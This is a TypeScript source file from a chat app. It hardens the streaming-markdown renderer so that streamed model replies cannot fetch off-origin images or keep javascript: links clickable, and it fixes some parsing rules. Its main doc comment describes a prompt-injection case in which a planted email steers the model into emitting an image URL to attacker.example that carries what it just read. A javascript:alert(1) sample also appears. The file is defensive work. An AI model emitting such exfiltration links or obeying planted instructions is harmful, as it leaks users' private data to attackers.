import * as smd from 'streaming-markdown';

import { isOwnOriginImage, isSiteRelativePath } from '@/components/Markdown';

/**
 * An http(s) URL to link a refused image to, or null for anything else — a
 * `javascript:` source must not become a clickable anchor on the way to being
 * made safe.
 */
function linkableUrl(value: string): string | null {
  try {
    const url = new URL(value, window.location.origin);

    return url.protocol === 'http:' || url.protocol === 'https:' ? url.href : null;
  } catch {
    return null;
  }
}

/**
 * Where a streamed link may point: a path on this site, an http(s) URL or a
 * `mailto:`, or nowhere. `null` for anything else, `javascript:` first among
 * them, and also `data:`, `intent:` and app schemes such as `companion://`.
 *
 * The same allowance `Markdown` gets from react-markdown's URL transform for a
 * stored message, minus the chat-protocol schemes nothing here links to.
 */
function linkTarget(value: string): { href: string; offOrigin: boolean } | null {
  if (isSiteRelativePath(value)) {
    return { href: value.replace(/[\t\n\r]/g, ''), offOrigin: false };
  }

  try {
    // No base: a value that is not already absolute is refused, not resolved.
    const url = new URL(value);

    if (url.protocol === 'mailto:') {
      return { href: url.href, offOrigin: false };
    }

    if (url.protocol === 'http:' || url.protocol === 'https:') {
      return { href: url.href, offOrigin: url.origin !== window.location.origin };
    }
  } catch {
    // Not a URL at all.
  }

  return null;
}

/**
 * `streaming-markdown`'s DOM renderer, holding images to {@link isOwnOriginImage}
 * and links to {@link linkTarget}.
 *
 * The live reply is not rendered by `Markdown`: while a turn streams, `Chat`
 * writes every TEXT and THINK frame straight into the DOM through this
 * renderer, and only a reloaded message goes through `Markdown` and its
 * `MarkdownImage`. The stock renderer opens an `<img>` at `![` and sets `src`
 * to whatever the model wrote the moment the `)` arrives — so a model steered
 * by a planted email into ending its reply with
 * `![](https://attacker.example/log?d=<what it just read>)` had the reader's
 * browser send that query string off as the reply painted, whatever the stored
 * copy rendered as later. The gateway CSP allows `img-src *`, so nothing
 * downstream stops it.
 *
 * `set_attr` is the only place a URL reaches the element, and the `<img>` has
 * no `src` — so fetches nothing — until then. That is the hook wrapped:
 * an own-origin source is set as before, and anything else replaces the
 * still-empty `<img>` with the link `MarkdownImage` renders (the alt text, or
 * the URL, opening in a new tab with no referrer). Nothing is fetched.
 *
 * Links take the same route. The stock renderer hands the `[text](target)`
 * target, and a bare http(s) URL, straight to `setAttribute('href', …)`. React
 * never sees this DOM, so neither its `javascript:` guard nor react-markdown's
 * URL transform applies, and a streamed `javascript:` link stayed clickable
 * until the thread reloaded. On the phone apps, which load the bundle with no
 * CSP, tapping it ran script with the app's plugins in reach. A refused target
 * turns the anchor into a plain `<span>` holding its text.
 */
export function streamingMarkdownRenderer(root: HTMLElement): smd.Default_Renderer {
  const renderer = smd.default_renderer(root);

  return {
    ...renderer,
    set_attr(data, type, value) {
      if (type === smd.Attr.Href) {
        const anchor = data.nodes[data.index];
        const target = linkTarget(value);

        if (!target) {
          // Plain text, as `Markdown` renders the same reply once it is
          // stored. An anchor with no `href` goes nowhere, but the chat's
          // prose styles still underline it as a link.
          const text = document.createElement('span');

          text.append(...anchor.childNodes);
          anchor.replaceWith(text);
          data.nodes[data.index] = text;

          return;
        }

        anchor.setAttribute('href', target.href);

        if (target.offOrigin) {
          anchor.setAttribute('target', '_blank');
          anchor.setAttribute('rel', 'noopener noreferrer');
        }

        return;
      }

      if (type !== smd.Attr.Src) {
        smd.default_set_attr(data, type, value);

        return;
      }

      const image = data.nodes[data.index];
      // The stock renderer appends the alt text to the open token, which for
      // an image is the <img> itself — where nothing ever displays it.
      const alt = image.textContent ?? '';

      if (isOwnOriginImage(value)) {
        image.textContent = '';
        image.setAttribute('alt', alt);
        image.setAttribute('src', value);

        return;
      }

      const link = document.createElement('a');
      const href = linkableUrl(value);

      if (href) {
        link.href = href;
      }

      link.rel = 'noopener noreferrer';
      link.target = '_blank';
      link.dataset.remoteImage = '';
      link.textContent = alt || value;

      image.replaceWith(link);
      data.nodes[data.index] = link;
    },
  };
}

/** A letter or digit: what CommonMark counts as the inside of a word. */
const WORD_CHARACTER = /^[\p{L}\p{N}]$/u;

const UNDERSCORE_RUN = /^_+$/;

/** A run of underscores, a `)` or any stretch without either. */
const WRITE_PIECES = /_+|\)|[^_)]+/g;

/** Where `streaming-markdown` reads a `_` as the start or end of emphasis. */
const INLINE_TEXT = new Set<number>([
  smd.Token.Paragraph,
  smd.Token.Heading_1,
  smd.Token.Heading_2,
  smd.Token.Heading_3,
  smd.Token.Heading_4,
  smd.Token.Heading_5,
  smd.Token.Heading_6,
  smd.Token.Italic_Ast,
  smd.Token.Italic_Und,
  smd.Token.Strong_Ast,
  smd.Token.Strong_Und,
  smd.Token.Strike,
  smd.Token.Link,
  smd.Token.List_Item,
  smd.Token.Table_Cell,
]);

const UNDERSCORE_EMPHASIS = new Set<number>([smd.Token.Italic_Und, smd.Token.Strong_Und]);

interface WriteState {
  /** The last character written. */
  last: string;
  /** The character before the run of underscores the parser is holding, if any. */
  beforeRun: string;
}

const writeStates = new WeakMap<smd.Parser, WriteState>();

/**
 * `smd.parser_write`, with two CommonMark rules the parser does not follow, so
 * a streamed reply reads the way `Markdown` renders it once it is stored.
 *
 * A `_` inside a word is a plain character. The parser opens emphasis at any
 * `_` followed by a non-space, so `[IMG_2018.jpg](/content/…)` came out as
 * "IMG" and an italic "2018.jpg](/content/…)", with the link markup on screen
 * and nothing to click. CommonMark lets a run of `_` open emphasis only when a
 * letter or digit does not come right before it and close emphasis only when
 * one does not come right after it. The parser holds a run of `_` until the
 * character after it shows what it starts. So the run is checked there, before
 * that character goes in. When it can do neither it is written as text.
 *
 * A link target may hold balanced parentheses. The parser ends the target at
 * its first `)`, so `[a](javascript:alert(1))` left a stray ")" after the
 * link text and `(https://en.wikipedia.org/wiki/Mercury_(planet))` lost the
 * end of its address. A `)` that closes a `(` inside the target is added to it.
 *
 * Both look at the parser's own fields, the ones its type declares: `pending`
 * holds the characters it has not decided on yet and `token` is the innermost
 * element it is writing into.
 */
export function writeStreamingMarkdown(parser: smd.Parser, chunk: string): void {
  let state = writeStates.get(parser);

  if (!state) {
    state = { last: '', beforeRun: '' };
    writeStates.set(parser, state);
  }

  for (const [piece] of chunk.matchAll(WRITE_PIECES)) {
    const first = piece[0];

    if (first === '_') {
      if (state.last !== '_') {
        state.beforeRun = state.last;
      }
    } else {
      settleUnderscores(parser, state.beforeRun, first);
    }

    if (first === ')' && closesParenthesisInTarget(parser)) {
      parser.pending += ')';
    } else {
      smd.parser_write(parser, piece);
    }

    state.last = Array.from(piece).at(-1) ?? '';
  }
}

/**
 * Write out a held run of `_` as text when it can neither open emphasis (a
 * letter or digit before it) nor close the `_` emphasis it is in (a letter or
 * digit after it too).
 */
function settleUnderscores(parser: smd.Parser, before: string, next: string): void {
  if (
    !UNDERSCORE_RUN.test(parser.pending) ||
    !INLINE_TEXT.has(parser.token) ||
    !WORD_CHARACTER.test(before)
  ) {
    return;
  }

  if (UNDERSCORE_EMPHASIS.has(parser.token) && !WORD_CHARACTER.test(next)) {
    return;
  }

  parser.text += parser.pending;
  parser.pending = '';
}

/** Is the parser inside a link or image target with a `(` still open? */
function closesParenthesisInTarget(parser: smd.Parser): boolean {
  if (parser.token !== smd.Token.Link && parser.token !== smd.Token.Image) {
    return false;
  }

  if (!parser.pending.startsWith('](')) {
    return false;
  }

  let depth = 0;

  for (const char of parser.pending.slice(2)) {
    if (char === '(') {
      depth += 1;
    } else if (char === ')') {
      depth -= 1;
    }
  }

  return depth > 0;
}
